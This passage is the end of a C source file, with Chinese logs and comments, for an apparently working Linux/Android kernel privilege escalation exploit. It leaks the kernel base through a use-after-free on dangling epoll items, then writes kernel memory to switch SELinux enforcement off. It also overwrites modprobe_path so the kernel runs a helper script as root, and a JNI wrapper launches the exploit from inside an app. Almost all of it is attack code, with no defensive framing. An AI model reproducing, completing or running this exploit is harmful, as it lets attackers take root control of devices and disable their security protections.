                log_line("[-] %d 次尝试的基址都不可信，停止（内核一个字都没写）\n", LEAK_TRIES);
                log_line("[-] 本次已留下 %d 个悬空 epoll 项，重启后再试\n", g_uaf_rounds);
                fail_stay_alive(base_low != KASLR_EXPECT_LOW
                                    ? "基址对齐校验不通过"
                                    : "基址范围校验不通过");
                return 1;
            }
            leak_ok = 1;
            g_uaf_streak = 0;
            break;
        }
        if (!leak_ok) {
            fail_stay_alive("泄漏循环没有拿到可用结果");
            return 1;
        }
        /* 兜底：写内核之前再独立核一遍。循环里每个不可信分支都已经 continue 或退出，
         * 这里再复核一次，保证"判定不可信就一个字都不写"不依赖分支是否写漏。 */
        if (!base_is_trusted(base)) {
            log_line("[-] 兜底校验：基址 0x%lx（低 21 位 0x%lx）不可信，停止\n",
                     (unsigned long)base, (unsigned long)base_low);
            log_line("[-] 本次一个字都没有写进内核，进程将保持存活以避免关闭悬空 epoll\n");
            fail_stay_alive("基址兜底校验不通过");
            return 1;
        }

        unsigned char zero4[4] = {0, 0, 0, 0};
        if (kwrite_retry(base + off_selinux, zero4, 4, 4))
            log_line("[!] 写 selinux_enforcing 失败（重试 4 次仍不符）\n");
        else
            log_line("[+] 已写 selinux_enforcing=0\n");

        int enf = open("/sys/fs/selinux/enforce", O_RDONLY);
        if (enf >= 0) {
            char eb[16] = {0};
            int en = read(enf, eb, sizeof(eb) - 1);
            close(enf);
            if (en > 0) log_line("[+] 回读 /sys/fs/selinux/enforce = %s", eb);
            if (en > 0 && eb[0] != '0') {
                log_line("[-] selinux_enforcing 写入未生效，停止后续写入\n");
                log_line("[*] 保持进程存活，避免关闭悬空 epoll 触发清理\n");
                handoff_fds();
                for (;;) sleep(3600);
            }
        }

        /* 4.4 的 modprobe_path 是 256 字节（KMOD_PATH_LEN）。
         * 这里原来是 64，把长路径截断成不存在的文件，内核执行失败，
         * 后面就走进「三轮都没能让内核执行 helper」那条从未验证过的分支。
         * 2026-11-09 新包名把路径撑到 70 字节，正好踩中。 */
        char pathbuf[256];
        memset(pathbuf, 0, sizeof(pathbuf));
        if (strlen(script) >= sizeof(pathbuf)) {
            log_line("[-] helper 路径 %d 字节，超过内核 modprobe_path 的 255 上限，拒绝写入\n",
                     (int) strlen(script));
            log_line("[*] 保持进程存活，避免关闭悬空 epoll 触发清理\n");
            handoff_fds();
            for (;;) sleep(3600);
        }
        strncpy(pathbuf, script, sizeof(pathbuf) - 1);
        size_t plen = strlen(pathbuf) + 1;

        int triggered = 0;
        /* 保留历史的三轮重试（0.9 起的设定），不要削。
         * 2026-11-09 的 panic 不是因为轮数多，是因为路径被截断导致每一轮都必然无效，
         * 才会一路写到第三轮。路径修好之后第一轮就会成功，后两轮根本不会执行。 */
        for (int round = 1; round <= 3 && !triggered; round++) {
            if (kwrite_retry(base + off_modprobe, pathbuf, plen, 4)) {
                log_line("[!] 第 %d 轮：写 modprobe_path 失败\n", round);
                continue;
            }
            log_line("[+] 第 %d 轮：已写 modprobe_path=%s\n", round, pathbuf);
            if (trigger_modprobe(script) >= 500) {
                triggered = 1;
                break;
            }
            log_line("[!] 第 %d 轮触发无效，重写后重试\n", round);
        }
        if (!triggered) {
            log_line("[-] 三轮都没能让内核执行 helper。内核已处于弱化状态（SELinux 已关），\n");
            log_line("[-] 但 root 没有拿到。本次必须重启，不要强杀本进程。\n");
        }
        log_line("[*] 触发完成，正在把 fd 交给 keeper\n");
        handoff_fds();
        log_line("[*] 进程保持存活（即使被系统杀掉也安全）\n");
        for (;;) sleep(3600);
        return 0;
    }

    fprintf(stderr, "usage: %s leak | kwrite <addr_hex> <data_hex> | auto <off_ep> <off_selinux> <off_modprobe> <script>\n", argv[0]);
    return 2;
}


/* ---------- JNI / in-process entry ---------- */

void cve2215_set_paths(const char *log_path, const char *trigger_path) {
    if (log_path) {
        strncpy(g_log_path, log_path, sizeof(g_log_path) - 1);
        g_log_path[sizeof(g_log_path) - 1] = 0;
    }
    if (trigger_path) {
        strncpy(g_trigger_path, trigger_path, sizeof(g_trigger_path) - 1);
        g_trigger_path[sizeof(g_trigger_path) - 1] = 0;
    }
}

/*
 * Runs the exploit in the calling thread. On success it never returns
 * (keeps the thread/process alive to avoid dangling epoll cleanup).
 * On failure it returns non-zero via longjmp or cve2215_main's return.
 */
int cve2215_run_jni(const char *log_path, const char *trigger_path,
                    const char *script,
                    unsigned long off_ep, unsigned long off_selinux,
                    unsigned long off_modprobe) {
    cve2215_set_paths(log_path, trigger_path);
    g_jni_mode = 1;
    setenv("CVE2215_FG", "1", 1);

    if (setjmp(g_fail_jmp)) {
        log_line("[-] JNI exploit aborted (longjmp)\n");
        handoff_fds();
        return -1;
    }

    char ep[32], se[32], mp[32];
    snprintf(ep, sizeof(ep), "0x%lx", off_ep);
    snprintf(se, sizeof(se), "0x%lx", off_selinux);
    snprintf(mp, sizeof(mp), "0x%lx", off_modprobe);
    char *argv[] = {"cve2215", "auto", ep, se, mp, (char *)script, NULL};
    return cve2215_main(6, argv);
}
